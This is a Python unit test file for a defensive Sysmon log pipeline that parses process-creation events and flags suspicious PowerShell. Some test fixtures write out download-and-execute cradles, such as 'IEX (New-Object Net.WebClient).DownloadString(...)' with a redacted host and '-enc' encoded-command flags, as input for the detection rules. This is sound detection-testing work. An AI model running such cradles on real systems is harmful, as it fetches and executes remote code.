import json
import sys
import tempfile
import unittest
from pathlib import Path
from uuid import uuid4
from xml.sax.saxutils import escape

from src.detection_engine import DetectionEngine, build_alert
from src.feature_extractor import (
    extract_features,
    is_powershell_process,
    is_remote_management_host,
    match_indicators,
)
from src.pipeline import run_pipeline
from src.schemas import CandidateSecurityEvent
from src.sysmon_parser import iter_candidate_events


PROJECT_ROOT = Path(__file__).resolve().parents[1]
RULES = PROJECT_ROOT / "config" / "selected_detection_rules.yml"


def xml_event(event_id=1, image=r"C:\Fixture\powershell.exe", command="powershell.exe -NoProfile", process_id="200", include_optional=True):
    optional = ""
    if include_optional:
        optional = (
            "<Data Name='CurrentDirectory'>C:\\Fixture\\</Data>"
            "<Data Name='IntegrityLevel'>High</Data>"
            "<Data Name='Hashes'>SHA256=" + "a" * 64 + "</Data>"
            "<Data Name='ParentProcessGuid'>{22222222-2222-2222-2222-222222222222}</Data>"
            "<Data Name='ParentProcessId'>100</Data>"
            "<Data Name='ParentImage'>C:\\Fixture\\cmd.exe</Data>"
            "<Data Name='ParentCommandLine'>cmd.exe</Data>"
        )
    return (
        "<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'>\n"
        "<System><Provider Name='Microsoft-Windows-Sysmon'/><EventID>%s</EventID>"
        "<TimeCreated SystemTime='2021-03-01T00:00:00Z'/><EventRecordID>1</EventRecordID>"
        "<Execution ProcessID='50'/><Computer>fixture-host</Computer><Security UserID='S-1-5-18'/></System>\n"
        "<EventData><Data Name='UtcTime'>2021-03-01 00:00:00.000</Data>"
        "<Data Name='User'>LAB\\fixture</Data>"
        "<Data Name='ProcessGuid'>{11111111-1111-1111-1111-111111111111}</Data>"
        "<Data Name='ProcessId'>%s</Data><Data Name='Image'>%s</Data>"
        "<Data Name='CommandLine'>%s</Data>%s</EventData>\n</Event>\n"
    ) % (event_id, process_id, escape(image), escape(command), optional)


def candidate(image=r"C:\Fixture\powershell.exe", command="powershell.exe -NoProfile"):
    return CandidateSecurityEvent(
        internal_event_id=uuid4(), timestamp="2021-03-01T00:00:00Z", computer="fixture-host",
        event_id=1, event_type="process_create", source_type="XmlWinEventLog", dataset_id="fixture",
        mitre_technique="T1059.001", original_file_name="fixture.xml", original_record_index=1,
        process_image=image, command_line=command, parent_process_image=r"C:\Fixture\cmd.exe",
    )


class EnvironmentTests(unittest.TestCase):
    def test_python_311_and_dependencies_import(self):
        import pydantic
        import yaml
        self.assertEqual(sys.version_info[:2], (3, 11))
        self.assertTrue(pydantic.__version__)
        self.assertTrue(yaml.__version__)


class FormalParserTests(unittest.TestCase):
    def write_log(self, text):
        directory = tempfile.TemporaryDirectory()
        self.addCleanup(directory.cleanup)
        path = Path(directory.name) / "sample.xml"
        path.write_text(text, encoding="utf-8")
        return path

    def test_multiline_xml_event_is_one_record(self):
        items = list(iter_candidate_events(self.write_log(xml_event())))
        self.assertEqual(len(items), 1)
        self.assertIsNotNone(items[0].event)

    def test_only_event_id_1_is_output(self):
        items = list(iter_candidate_events(self.write_log(xml_event(3) + xml_event(1))))
        self.assertEqual([item.event_id for item in items], [3, 1])
        self.assertIsNone(items[0].event)
        self.assertIsNotNone(items[1].event)

    def test_real_fields_map_to_schema(self):
        event = list(iter_candidate_events(self.write_log(xml_event())))[0].event
        self.assertEqual(event.computer, "fixture-host")
        self.assertEqual(event.process_id, 200)
        self.assertEqual(event.file_hashes["SHA256"], "a" * 64)
        self.assertEqual(event.parent_process_id, 100)

    def test_missing_optional_fields_are_allowed(self):
        event = list(iter_candidate_events(self.write_log(xml_event(include_optional=False))))[0].event
        self.assertIsNone(event.current_directory)
        self.assertIsNone(event.parent_process_guid)

    def test_invalid_event_does_not_stop_next_event(self):
        items = list(iter_candidate_events(self.write_log(xml_event(process_id="bad") + xml_event(process_id="201"))))
        self.assertIsNotNone(items[0].error)
        self.assertEqual(items[0].event_id, 1)
        self.assertIsNotNone(items[1].event)
        self.assertEqual(items[1].event.process_id, 201)


class FeatureExtractorTests(unittest.TestCase):
    def test_powershell_image_classification(self):
        self.assertTrue(is_powershell_process(r"C:\X\PoWeRsHeLl.ExE"))
        self.assertTrue(is_powershell_process(r"C:\X\pwsh.exe"))
        self.assertTrue(is_powershell_process(r"C:\X\powershell_ise.exe"))
        self.assertFalse(is_powershell_process(r"C:\X\splunk-powershell.exe"))
        self.assertFalse(is_powershell_process(r"C:\X\wsmprovhost.exe"))

    def test_remote_management_host_is_separate(self):
        self.assertTrue(is_remote_management_host(r"C:\X\WSMPROVHOST.EXE"))
        event = extract_features(candidate(image=r"C:\X\wsmprovhost.exe", command="echo powershell"))
        self.assertFalse(event.is_powershell)
        self.assertTrue(event.is_remote_management_host)

    def test_encoded_parameter_boundaries(self):
        self.assertIn("encoded_command_short", match_indicators("powershell -enc AAA"))
        self.assertNotIn("encoded_command_short", match_indicators("tool -encryption value"))

    def test_download_keyword_boundaries(self):
        self.assertIn("iwr", match_indicators("powershell iwr https://redacted.invalid"))
        self.assertNotIn("iwr", match_indicators(r"C:\tools\iwr-helper.exe"))
        self.assertNotIn("iex", match_indicators(r"C:\tools\iex-helper.exe"))


class DetectionAndPipelineTests(unittest.TestCase):
    def setUp(self):
        self.engine = DetectionEngine(RULES)

    def test_non_powershell_never_matches_selected_rules(self):
        event = extract_features(candidate(image=r"C:\Fixture\cmd.exe", command="cmd.exe IEX DownloadString -enc AAA"))
        self.assertEqual(self.engine.evaluate(event), [])

    def test_single_rule_match(self):
        event = extract_features(candidate(command="powershell.exe -enc AAA"))
        matches = self.engine.evaluate(event)
        self.assertEqual([item.rule_id for item in matches], ["SC-PS-001"])

    def test_single_event_can_match_both_rules(self):
        event = extract_features(candidate(command="powershell.exe -enc AAA; IEX (New-Object Net.WebClient).DownloadString('https://redacted.invalid')"))
        matches = self.engine.evaluate(event)
        self.assertEqual({item.rule_id for item in matches}, {"SC-PS-001", "SC-PS-004"})
        alert = build_alert(event, matches)
        self.assertEqual(len(alert.matched_rules), 2)

    def test_alert_id_is_stable_and_aggregation_is_one_alert(self):
        event = extract_features(candidate(command="powershell.exe -enc AAA; IEX test"))
        matches = self.engine.evaluate(event)
        first = build_alert(event, matches)
        second = build_alert(event, matches)
        self.assertEqual(first.alert_id, second.alert_id)
        self.assertEqual(first.source_event_id, event.internal_event_id)

    def test_jsonl_pipeline_output_and_deduplicated_alert(self):
        with tempfile.TemporaryDirectory() as directory:
            input_path = Path(directory) / "input.xml"
            output_path = Path(directory) / "alerts.jsonl"
            input_path.write_text(xml_event(command="powershell.exe -enc AAA; IEX test") + xml_event(command="powershell.exe Get-Date"), encoding="utf-8")
            stats = run_pipeline(input_path, output_path, RULES)
            rows = [json.loads(line) for line in output_path.read_text(encoding="utf-8").splitlines()]
            self.assertEqual(stats.event_id_1_count, 2)
            self.assertEqual(stats.unique_alert_count, 1)
            self.assertEqual(len(rows), 1)
            self.assertEqual(len(rows[0]["matched_rules"]), 2)


if __name__ == "__main__":
    unittest.main()
